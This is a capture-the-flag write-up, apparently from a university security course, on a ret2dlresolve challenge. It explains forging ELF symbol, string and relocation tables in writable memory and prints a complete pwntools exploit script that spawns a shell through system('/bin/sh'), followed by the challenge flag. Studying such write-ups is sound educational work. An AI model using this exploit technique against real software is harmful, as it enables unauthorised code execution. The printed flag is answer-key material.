![Screenshot from 2024-01-24 16-15-59](https://github.com/Curtico/cse4850-writeups/assets/31411535/78cf7118-3c13-4c8f-9b30-6a56f3c44356)

## Planning the exploit

This exploit is obnoxiously complicated.  The main idea revolves around the way dynamic symbols are resolved to externally linked addresses.  The important data structures involved here are as follows:

![Screenshot from 2024-01-24 16-18-27](https://github.com/Curtico/cse4850-writeups/assets/31411535/8192e293-c1c1-4cbb-a5e8-ecc81db1bca4)

These tables contain all of the info required to resolve external functions.  If we recreate these in a memory location we control, we can populate them in such a way that it resolves any external function we want.  This allows us to call `system("/bin/sh")` even if neither `system` nor `/bin/sh` exist in the challenge binary.

To get started, we need a few primitives.

1. Stack buffer overflow
2. Write primitive
3. Writable memory space

![Screenshot from 2024-01-24 16-28-11](https://github.com/Curtico/cse4850-writeups/assets/31411535/5c52f356-18d3-4d5c-aaf2-b5b9c641fe26)

The overflow is immediately obvious, since the program takes input using `gets`.

![Screenshot from 2024-01-24 16-29-41](https://github.com/Curtico/cse4850-writeups/assets/31411535/788bd0ff-297b-4c64-bab3-8f57aebc0def)

We also have plenty of writeable memory to work with.

![image](https://github.com/Curtico/cse4850-writeups/assets/31411535/b508f4a7-602b-4e1c-8641-face76513212)

There is no `pop rdi` gadget, but it looks like we can use this sequence of instructions to populate `rdi` from `r10`.

Putting all of this together, we can easily call `gets` to write our fake tables into memory.  All that would need to happen after that is to return to the `plt` with the appropriate parameters.

## Writing the exploit

Building these fake tables requires a lot of math, and I hate math.  So I just copied [someone else's script](https://github.com/tj-oconnor/undergrad-vr/blob/main/docker/demos/ret2dlresolve-demo/pwn-ret2dlresolve.py) and changed the values accordingly, making sure to change any references to `pop rdi` since we are using `pop r10; ret; mov rdi, r10; ret;` instead.

```py
#!/usr/bin/env python3

from pwn import *

context.terminal = ["tmux", "splitw", "-h"]
e = ELF(args.BIN)

if args.LIBC:
    libc = ELF(args.LIBC)
else:
    libc = e.libc

r = ROP(e)

gs = '''
b *0x401020
continue
'''

RHOST = ''
RPORT = ''

def start():
    if args.GDB:
        return gdb.debug(e.path, gdbscript=gs)
    elif args.REMOTE:
        return remote("cse4850-ret2dlresolve-1.chals.io", 443, ssl=True, sni="cse4850-ret2dlresolve-1.chals.io")
    else:
        return process(e.path)
p = start()

# Fun stuff goes here
symbtab = 0x4003d0
strtab = 0x4004a8
jmp_rel = 0x4005d0

writeable_mem = 0x4040d8

fake_strtab = writeable_mem
fake_symbtab = writeable_mem + 0x18
fake_rel = writeable_mem + 0x38
fake_args = writeable_mem + 0x50

fake_reloc_arg = int((fake_rel-jmp_rel)/0x18)

# Call gets() to set up fake structs
chain = cyclic(16)
chain += p64(r.find_gadget(['ret'])[0])
chain += p64(r.find_gadget(['pop r10', 'ret'])[0])
chain += p64(writeable_mem)
chain += p64(0x0000000000401190) # mov rdi, r10; ret
chain += p64(e.sym['gets'])

# Fake structs to be written to memory
payload = b'system\x00\x00'     # symbol name
payload += p64(0)               # padding
payload += p64(0)               # padding

payload += p32(fake_strtab - strtab)    # st_name
payload += p8(0)                        # st_info
payload += p8(0)                        # st_other
payload += p16(0)                       # st_shndx
payload += p64(0)                       # st_value
payload += p64(0)                       # st_size
payload += p64(0)                       # padding

r_info = int((fake_symbtab - symbtab) / 0x18) << 32 | 0x7

payload += p64(writeable_mem)   # r_offset
payload += p64(r_info)          # r_info
payload += p64(0)               # padding

payload += b'/bin/sh\0'        # /bin/sh

# Call plt init
chain += p64(r.find_gadget(['pop r10', 'ret'])[0])
chain += p64(fake_args)
chain += p64(0x0000000000401190) # mov rdi, r10; ret
chain += p64(0x401020)          # init_plt
chain += p64(fake_reloc_arg)

p.sendline(chain)
p.sendline(payload)
```

![Screenshot from 2024-01-24 16-35-43](https://github.com/Curtico/cse4850-writeups/assets/31411535/b97d55c6-8605-41db-86a2-517d91b1eedb)

**flag{tH4ts_t43_RETurn_2URsELF}**
